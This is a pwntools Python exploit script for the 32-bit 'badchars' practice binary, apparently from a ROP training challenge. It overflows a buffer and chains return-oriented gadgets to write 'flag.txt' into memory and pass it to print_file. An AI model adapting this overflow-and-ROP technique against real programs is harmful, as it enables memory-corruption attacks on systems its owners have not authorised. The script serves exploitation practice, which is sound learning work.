from pwn import *

exe = './badchars32'
elf = context.binary = ELF(exe)
context.log_level = 'debug'
    
print_file = 0x080483d0
add_ret = 0x8048543     # add BYTE PTR [ebp+0x0],bl; ret
mov_ret = 0x804854f     # mov DWORD PTR [edi],esi; ret
pop_ebx = 0x0804839d
pop_ebp = 0x080485bb
pop_esi_edi_ebp = 0x080485b9
bss = 0x804a030

p = process()

payload = flat(
    b'A' * 44,
    pop_esi_edi_ebp,
    b'flag',
    bss,
    b'JUNK',
    mov_ret,            # bss: "flag"
    
    pop_esi_edi_ebp,
    b'.txt',
    bss+4,
    b'JUNK',
    mov_ret,            # bss: "flag.txt"
)
payload += flat(
    print_file,
    b'JUNK',
    bss
)
p.sendafter(b'> ', payload)
p.interactive()